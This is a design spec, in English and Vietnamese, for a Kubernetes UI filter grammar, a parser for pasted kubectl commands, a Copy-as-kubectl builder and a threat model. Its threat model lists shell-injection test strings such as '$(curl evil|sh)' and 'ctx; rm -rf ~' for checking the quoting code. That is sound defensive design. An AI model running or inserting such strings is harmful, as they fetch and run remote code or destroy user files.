# CS-06b-1 — Design: filter grammar v2 (column filters, `--sort-by`, `-o wide`, paste `kubectl get …`), Copy as kubectl, route codec

- **Zone:** **C** only (`ui/src/**`, docs). No Zone A/B: no new IPC command/event, no `bindings.ts` change, no `ui/package.json`/lockfile change, no capability (clipboard = web `navigator.clipboard.writeText` on a user gesture).
- **Implementer đề xuất:** model rẻ (OpenCode, `ai/oc/*`) — pure TS with detailed failing tests; Claude reviews. Layer order: `columns.ts` → `sort.ts` → `parse.ts` → `kubectl.ts` → `route.ts` → `clipboard.ts` → `FilterBar.tsx` → `App.tsx`.
- **Phụ thuộc:** CS-06 (filter lát 1, live table), CS-18a (activity pin), CS-15 (PodsTable actions column) — all on the base branch `ai/cc/p1-integration`.
- **Deps mới:** none (npm or crate).
- **Design gate (DECISIONS #28):** touches `ui/` → `feature.md` + `ui-ux.md` (designer) + `design-review.md` `VERDICT: APPROVED` (Claude) are required before code. The planner does not write them.

## Context

UXR-29 #1/#3/#7 (user-habits.md), ui-shell §5.1 (route, §11 q12 / §13 #12 → `?ns=&l=&fs=&sort=`), §5.3 (filter bar), §6.1 (C8 "Copy as kubectl"), §9 (untrusted text), DECISIONS #29 (never touch kubeconfig/`current-context`; per-activity context pin). CS-06 design §Filter grammar is **frozen** — this change only **extends** it; every CS-06 input keeps its CS-06 result except the ones listed in §Behaviour changes.

## Behaviour changes vs CS-06 (intentional)

1. `--sort-by …` and `-o wide` (all spellings) were "unsupported flag" errors → now accepted.
2. A term whose leading `[A-Za-z]+` run is a **known column name** followed by an operator (`status:x`, `name=x`, `restarts>3`) was a text term → now a column term. Unknown names (`app=web`, `nginx:1.25`) stay text.
3. An unknown name followed by `>`/`<`/`>=`/`<=` (`restart>3`) was a text term → now an error (a typo must not silently hide every row).
4. Input starting with `kubectl|kubecolor|oc` + ≥ 1 more token, or `k get`, was free text → now **paste mode**.
5. Input > 8192 chars or > 128 tokens → error (was unbounded).

### Superseded tests

`ui/src/lib/filter/parse.test.ts` › "unsupported kubectl flags name the flag (CS-06b scope)": the flag list loses `--sort-by=.metadata.name` (now supported) and gains `--watch`. Assertions unchanged (`-o` bare still errors at col 7 with `-o` in the message; `-L`, `--show-labels`, `-w` stay unsupported when typed). Edited by the planner in the `[red]` commit; the implementer must not touch it.

## Frozen interfaces

### AST v2 — `ui/src/lib/filter/parse.ts`

```ts
export type FilterTerm =
  | { kind: "text"; value: string; negate: boolean }
  | { kind: "regex"; source: string; negate: boolean }
  | ColumnTerm;                                   // from ./columns
export type FilterAst = {
  scope: FilterScope | null; labelSelector: string | null; fieldSelector: string | null; terms: FilterTerm[];
  sort?: SortSpec;          // absent = store order
  output?: "wide";          // absent = default
  ignored?: string[];       // paste mode only; flag NAMES, de-duplicated, input order; absent when none
};
export const MAX_FILTER_INPUT_LENGTH = 8192;
export const MAX_FILTER_TOKENS = 128;
export const PASTE_PREFIXES = ["kubectl", "kubecolor", "oc", "k"] as const;
export const EMPTY_FILTER: FilterAst;              // unchanged shape: { scope:null, labelSelector:null, fieldSelector:null, terms:[] }
export function parseFilter(input: string): ParseResult;      // grammar v2 below
export function filterChips(ast: FilterAst): FilterChip[];    // + column/sort/output chips
export function hasServerPart(ast: FilterAst): boolean;       // UNCHANGED (sort/output/columns are local)
```

**Rule (AST v2):** `sort`, `output`, `ignored` are **absent** (not `null`, not `[]`) at their default, so every CS-06 AST keeps its exact shape — the frozen `parse.test.ts` compares whole ASTs with `toEqual`. Consumers read `ast.sort ?? null`.

### Grammar v2 (extends CS-06 §Filter grammar)

```
input   := (≤ 8192 chars, ≤ 128 tokens)  paste | typed
typed   := token*                                         CS-06 rules, plus:
flag    += --sort-by SORT | --sort-by=SORT                local
         | (-o | --output) wide | (-o|--output)=wide | -owide          local (no-op)
term    := ['!'] ( '/' REGEX '/' | COLUMN OP VALUE | TEXT )
COLUMN  := status | name | namespace | ns | ready | restarts | node | ip | age
OP      := >= | <= | != | : | = | > | <                   (longest match first)
paste   := PREFIX ptoken*                                  see §Paste mode
```

- **Caps (checked first):** `input.length > 8192` → error `[8192, input.length)`, message contains `8192`. After tokenizing, `tokens.length > 128` → error from `tokens[128].start` to `input.length`, message contains `128`.
- **`--sort-by`:** value = inline after `=` or the next token; missing → error naming `--sort-by`; given twice → error naming `--sort-by`; value goes through `parseSortPath` — failure → error ``"`--sort-by`: " + message`` spanning the flag token (and its value token). Not a server part (no resubscribe).
- **`-o` / `--output`:** value `wide` (forms above) → `output: "wide"`; repeating `-o wide` is idempotent; missing value → error naming `-o`/`--output` and `wide`; any other value → error ``only `-o wide` is supported in the filter bar`` (contains `-o` and `wide`; the bad value is not echoed). Error spans the flag token.
- **Typed `-L` / `--label-columns` / `--show-labels` / `-w` / `--watch` / anything else** → the CS-06 "unsupported flag" error (message names the flag only — text before `=` — never its value). Message may point to CS-06b-2 for labels.
- **Column term:** after `!` stripping and the regex check, `parseColumnTerm(body, negate)` — `null` → text term, `ok` → push the column term, error → `FilterError` spanning the whole token.
- **Chips:** order = scope → `-l` → `--field-selector` → terms (input order; column chip label = `columnTermLabel`) → `{key:"sort", label:"--sort-by=<canonical path>", source:"local"}` → `{key:"output", label:"-o wide", source:"local"}`. `ignored` never produces chips.

### Column filters — `ui/src/lib/filter/columns.ts` (stub committed; semantics in the file header)

```ts
export const COLUMN_NAMES = ["status","name","namespace","ready","restarts","node","ip","age"] as const;
export type ColumnName = (typeof COLUMN_NAMES)[number];
export const COLUMN_ALIASES: Readonly<Record<string, ColumnName>>;   // { ns: "namespace" }
export type ColumnOp = ":" | "=" | "!=" | ">" | "<" | ">=" | "<=";
export type ColumnTerm = { kind: "column"; column: ColumnName; op: ColumnOp; value: string; negate: boolean };
export const MAX_COLUMN_VALUE_LENGTH = 253;
export const MAX_DURATION_LENGTH = 32;
export type ColumnParse = { ok: true; term: ColumnTerm } | { ok: false; message: string } | null;
export function parseDuration(text: string): number | null;
export function parseColumnTerm(body: string, negate: boolean): ColumnParse;
export function matchColumn(row: PodRow, term: ColumnTerm): boolean;   // applies negate
export function columnTermLabel(term: ColumnTerm): string;             // `[!]<canonical><op><value>`
```

| Column | Cell | Ops | Semantics |
|---|---|---|---|
| `status`, `name`, `namespace`/`ns`, `node`, `ip` | string (`null` → `""`) | `:` `=` `!=` | `:` case-insensitive substring; `=` case-insensitive equal; `!=` not equal. `> < >= <=` → error |
| `restarts` | integer | all | value = 1–9 ASCII digits; `:` ≡ `=` |
| `age` | `ageSecs` (live age from App) | `> < >= <=` | value = duration; `null` age never matches (before `!`); `: = !=` → error |
| `ready` | `"a/b"` | `:` `=` `!=` | value `n/n` (a === b) or `<int>/<int>`; `:` ≡ `=`; malformed cell never matches (before `!`); `> <…` → error |

- Duration: one or more `<1–9 digits><s|m|h|d>`, no sign/space/fraction, ≤ 32 chars; hand-written scan (no regex from user input → no ReDoS surface).
- Unknown column + `> < >= <=` → error naming the typed name and listing `COLUMN_NAMES`; unknown + `: = !=` → `null` (text). Empty value → error naming the column. Value > 253 → error containing `253`.
- `applyLocalFilter` (`apply.ts`) already routes `kind: "column"` to `matchColumn(row, term)` (wired in `[red]`); AND with other terms.

### Sort — `ui/src/lib/filter/sort.ts` (stub committed; semantics in the file header)

```ts
export const SORT_PATHS = {
  ".metadata.name": "name", ".metadata.namespace": "namespace", ".metadata.creationTimestamp": "age",
  ".status.containerStatuses[0].restartCount": "restarts", ".spec.nodeName": "node", ".status.podIP": "ip",
} as const;
export type SortPath = keyof typeof SORT_PATHS;
export type SortSpec = { path: SortPath; column: ColumnName };
export const MAX_SORT_PATH_LENGTH = 256;
export function parseSortPath(raw: string): { ok: true; sort: SortSpec } | { ok: false; message: string };
export function sortRows(rows: readonly PodRow[], sort: SortSpec | null | undefined): PodRow[];
```
Normalise (trim, strip one `{…}`, prepend `.`), whitelist only (error lists every supported path), no JSONPath evaluation. Ascending; strings by code unit; restarts numeric; age = oldest first (larger `ageSecs` first); `null` cells last; ties by (namespace, name). Returns a copy, never mutates.

### Paste mode (in `parse.ts`)

- **Trigger:** `tokens[0] ∈ {kubectl, kubecolor, oc}` and `tokens.length ≥ 2`; or `tokens[0] === "k" && tokens[1] === "get"`. Otherwise typed mode (`kubectl` alone, `k nginx`, `oc` = text).
- **Pre-scan (before any other paste rule):** the first token containing `|` `;` `&` `<` `>` `` ` `` or `$(` → error at that token: ``shell syntax `<char>` is not supported — k8x never runs commands; paste only the `kubectl get …` part``. Lone `\` tokens (line continuation) are skipped.
- **Walk** `tokens[1..]` in order:
  - Supported flags exactly as typed mode (`-l`/`--selector`, `--field-selector`, `-n`/`--namespace`, `-A`/`--all-namespaces`, `--sort-by`, `-o wide`).
  - `-o`/`--output` with a value ≠ `wide` (any form, incl. `-oyaml`) → ignored as `-o` / `--output` (value dropped).
  - **Ignored, no value:** `-w`, `--watch`, `--watch-only`, `--no-headers`, `--show-labels`, `--show-kind`, `--ignore-not-found`, `--show-managed-fields`, `--insecure-skip-tls-verify` (an inline `=value` is dropped too).
  - **Ignored, with value** (inline `=v` or next token, consumed and dropped; missing value is not an error): `-L`, `--label-columns`, `--context`, `--cluster`, `--user`, `--kubeconfig`, `--token`, `--server`, `-s`, `--as`, `--as-group`, `--as-uid`, `--username`, `--password`, `--certificate-authority`, `--client-certificate`, `--client-key`, `--tls-server-name`, `--request-timeout`, `--chunk-size`, `--template`, `-v`, `--v`.
  - Any other flag → error ``unsupported flag `<name>` in pasted command`` (name = text before `=`; the value is never echoed).
  - Positionals: 1st must be `get` (else error containing `get`); 2nd = resource `pods|pod|po` or `<that>/<NAME>` (else error containing `pods`, e.g. ``this view shows pods — `kubectl get <kind>` lands with CS-13a``; missing → error containing `pods`); further positionals = pod names. At most **one** name in total (error containing `name` otherwise); a name must be a DNS-1123 subdomain ≤ 253 (error containing `name`). The name becomes the field requirement `metadata.name=<NAME>`, appended **after** explicit `--field-selector` parts.
  - No local terms are ever produced in paste mode.
- `ignored` = flag names as typed, de-duplicated, input order; set only when non-empty. Values of ignored flags never enter the AST, chips, errors, route or Copy-as-kubectl.
- `--context` etc. are **never honoured** — the view stays on the activity pin (UXR-1, DECISIONS #29).

### Copy as kubectl — `ui/src/lib/filter/kubectl.ts` (stub committed)

```ts
export type KubectlTarget = { context: string; namespace: string /* "*" = all */ };
export type KubectlCommand = { ok: true; command: string; omitted: string[] } | { ok: false; message: string };
export function shellQuote(value: string): string;
export function toKubectl(ast: FilterAst, target: KubectlTarget): KubectlCommand;
```
- `kubectl get pods --context <ctx> (-n <ns> | -A) [-l <sel>] [--field-selector <fs>] [--sort-by=<path>] [-o wide]`; `ast.scope` wins over `target.namespace`.
- `shellQuote` (POSIX): bare iff non-empty and only `[A-Za-z0-9_./:=,@%+-]`; else `'…'` with `'` → `'\''`.
- Control character (U+0000–U+001F, U+007F) in any emitted value, or empty context → `ok:false` (message never echoes the value).
- `omitted` = chip labels of text/regex/column terms (input order). `ignored` never emitted.

### Route codec — `ui/src/lib/filter/route.ts` (stub committed)

```ts
export const MAX_ROUTE_QUERY_LENGTH = 8192;
export const ROUTE_PARAMS = ["ns", "l", "fs", "sort", "o", "q"] as const;
export type RouteDecode = { ok: true; text: string; ast: FilterAst } | { ok: false; message: string };
export function toRouteQuery(ast: FilterAst): string;
export function routeToFilter(query: string): RouteDecode;
```
- Encode with `URLSearchParams` in `ROUTE_PARAMS` order; `ns=*` for `-A`; `q` = local terms as filter text (chip labels, a label with whitespace wrapped in `'…'`, or `"…"` if it contains `'`); empty AST → `""`; `ignored` never encoded.
- Decode (untrusted deep link): optional `?`; > 8192 chars → error with `8192`; unknown params ignored; duplicate known param → error naming it; rebuild filter text `(-n NS | -A) [-l 'L'] [--field-selector 'FS'] [--sort-by=S] [-o O] Q` (values quoted as above; a value containing both quote kinds → error) → `parseFilter` → its error message as is; `q` must parse (alone) to local terms only → else error mentioning `q`. Never connects or navigates.
- Round trip: every non-paste `parseFilter` AST survives `routeToFilter(toRouteQuery(ast))` with `toEqual`.
- **Not wired** into history/deep links in CS-06b-1 (no router exists; CS-06b-2/CS-16).

### Clipboard — `ui/src/lib/clipboard.ts` (stub committed)

`export function copyText(text: string): Promise<void>` — `navigator.clipboard.writeText`; rejects (never throws synchronously) when unavailable/refused; never logs the text. Web API on a click (user gesture) — no Tauri plugin, no capability (Zone A untouched). Real webview behaviour = manual evidence (EVD-2).

### FilterBar v2 — `ui/src/components/FilterBar.tsx`

Props (additive): `kubectlTarget?: KubectlTarget | null`.
- `filter-ignored` (`role="status"`) — shown when the APPLIED AST has `ignored`: text `Ignored from pasted command: <names joined ", ">` (names only).
- `copy-kubectl` — `<button type="button">Copy as kubectl</button>`, only when `kubectlTarget` is non-null (also with no filter applied). Click → parse `appliedText` (`""`/unparseable → `EMPTY_FILTER`) → `toKubectl` → ok: `await copyText(command)` → `copy-kubectl-status` (`role="status"`) text contains `Copied`, plus `Not included (local only): <omitted joined ", ">` when `omitted` is non-empty; rejected write → status contains `failed` (e.g. `Copy failed — clipboard unavailable`); builder error → status shows the builder message, `copyText` NOT called. Never throws.
- Placeholder may mention `restarts>3` / `--sort-by` / paste (not tested).

### App wiring — `ui/src/App.tsx`

- `visibleRows = sortRows(applyLocalFilter(rowsWithLiveAge, appliedAst.terms), appliedAst.sort)` (age filters/sorts use the live age).
- `<FilterBar … kubectlTarget={liveActivity ? { context: liveActivity.clusterId, namespace: liveActivity.namespace } : null} />`.
- `serverKey`/`buildArgs` unchanged → column/sort/output/ignored never resubscribe; a pasted command resubscribes through the CS-06 path (its scope/selectors), always on the activity's `clusterId`.
- No other App change (no route wiring, no new keybinding/command registry entry).

### Test ids (new, frozen)

`filter-ignored`, `copy-kubectl`, `copy-kubectl-status`.

## Mini threat model (Zone C — untrusted text in, shell-bound text out)

| Nguồn | Tin cậy | Giảm thiểu |
|---|---|---|
| Text dán vào filter (`kubectl get …` từ chat/runbook/issue) | untrusted, không giới hạn | cap 8192 ký tự + 128 token trước mọi xử lý; parse thuần, **không bao giờ** thực thi/shell-out/`eval`; chỉ verb `get` + resource pods; cú pháp shell (`| ; & < > \` $(`) → lỗi; cờ lạ → lỗi theo **tên**. |
| Credential trong lệnh dán (`--token=…`, `--kubeconfig …`, `--context …`, `--password …`) | bí mật | bỏ theo tên, value **không bao giờ** vào AST/chip/lỗi/route/clipboard (test `s3cr3t` / `prod-secret-ctx`); không bao giờ honour `--context`/`--kubeconfig`/`--server` (DECISIONS #29, UXR-1 pin); không đọc file nào. |
| Regex/biểu thức người dùng | ReDoS | regex vẫn chỉ qua `compileSafeRegex` (CS-06); lọc cột/duration/sort **không** dựng regex từ input (scan tay, whitelist); value ≤ 253, duration ≤ 32, sort path ≤ 256. |
| "Copy as kubectl" → user dán vào shell | output đi vào shell | mọi value qua `shellQuote` POSIX (single-quote); ký tự điều khiển (newline…) → từ chối tạo lệnh; context name (từ kubeconfig, có thể độc) cũng được quote; test `$(curl evil|sh)`, `ctx; rm -rf ~`. PowerShell khác quoting → câu hỏi mở 3. |
| Route query (deep link nội bộ) | untrusted | cap 8192; param trùng → lỗi; `q` không được chứa flag/server part; tái dựng text → `parseFilter` (mọi cap/kiểm tra CS-06/06b); chỉ trả AST, không connect/navigate. |
| Clipboard | quyền web | chỉ ghi, chỉ khi click; không đọc clipboard; không plugin/capability mới; lỗi được báo, không throw; không log nội dung. |
| Text thô `appliedText` (có thể chứa `--token=…` vừa dán) | bí mật trong state UI | CS-06b-1 chỉ giữ trong state React của phiên (ô input hiển thị lại — người dùng tự dán); **không** persist/log/gửi đi đâu. **Bất biến cho CS-06b-2/CS-07/CS-16 (frozen):** mọi thứ được lưu hoặc chia sẻ (view có tên, history, deep link, settings) phải serialize qua `toRouteQuery(ast)` — **không bao giờ** `appliedText` — nên value của cờ bị bỏ không thể rơi xuống đĩa. |
| Render | XSS | notice/status/chip là text (React escape), không `dangerouslySetInnerHTML` (ui-shell §9). |

## Acceptance tests (đã commit, đỏ — chi tiết trong tasks.md)

`ui/src/lib/filter/{columns,sort,kubectl,route,parse.kubectl}.test.ts`, `ui/src/components/FilterBar.kubectl.test.tsx`, `ui/src/App.kubectl.test.tsx`.

## Evidence plan (docs/agent/04-evidence.md)

- **EVD-cs-06b-1-1** — video ≤ 60 s (mock mode hoặc kind): `restarts>3`, `!status:Running`, `age<10m`, `ready!=n/n` (chip `local`, không resubscribe), `--sort-by=.metadata.creationTimestamp` đổi thứ tự.
- **EVD-cs-06b-1-2** — video ≤ 60 s app Tauri thật: dán `kubectl get pods -n kube-system -l k8s-app=kube-dns -o wide -w --context x` → resubscribe, notice "Ignored … -w, --context"; dán `kubectl get pods | grep x` → lỗi inline; "Copy as kubectl" → dán vào terminal chạy được, ra cùng tập pod (kiểm clipboard thật trên webview).
- **EVD-cs-06b-1-3** — `just ui-check` + `just guard` xanh (log).

## Open questions (không chặn implement; mặc định trong ngoặc)

1. `:` trên cột chuỗi = substring không phân biệt hoa thường hay so khớp đúng? (**substring**; `=` là so khớp đúng.)
2. `--sort-by=.status.containerStatuses[0].restartCount` map sang cột Restarts = **tổng** mọi container (xấp xỉ, bằng nhau với pod 1 container) hay từ chối? (**chấp nhận, ghi chú xấp xỉ** — UXR-29 nêu đích danh path này.)
3. "Copy as kubectl": luôn kèm `--context <pin>` (**có** — lệnh không phụ thuộc `current-context`, DECISIONS #29); quoting chỉ POSIX `sh` (**có**; biến thể PowerShell ở CS-07 setting).
4. Dán lệnh có pipe (`kubectl get pods | grep x`): **từ chối** (mặc định) hay cắt bỏ phần sau `|`?
5. `-o wide` = no-op vì Node/IP đã là cột mặc định (**no-op, giữ trong AST để round-trip**); CS-06b-2 quyết nếu ẩn cột mặc định.
6. Route thêm `o` và `q` ngoài `?ns=&l=&fs=&sort=`; `-A` mã hoá `ns=*` (**thêm**; khớp `ALL_NAMESPACES`).
7. Paste trigger: `oc`/`kubectl` + bất kỳ token nào → paste mode (lọc text `oc foo` sẽ thành lỗi paste) (**chấp nhận**); `k` chỉ khi kèm `get`.
8. Tên pod đơn trong lệnh dán → `--field-selector metadata.name=` (server, đúng ngữ nghĩa kubectl) (**server**) hay lọc local?
9. Text thô đã dán có credential: có nên chuẩn hoá `appliedText` (bỏ cờ bị ignore) ngay khi Enter? (**Không ở CS-06b-1** — notice `filter-ignored` được dựng lại từ `appliedText`; thay vào đó **chốt bất biến**: persist/chia sẻ chỉ qua `toRouteQuery`, xem threat model.)
10. (CS-06b-2) `-L`/`--show-labels`: cần thêm label vào envelope `PodUpsert` (Zone B, additive) — cap số label/độ dài, có lộ label nhạy cảm? UXR-12: N subscription (đụng cap 8/cluster) hay `-A` + lọc local (đụng ngưỡng UXR-10)?
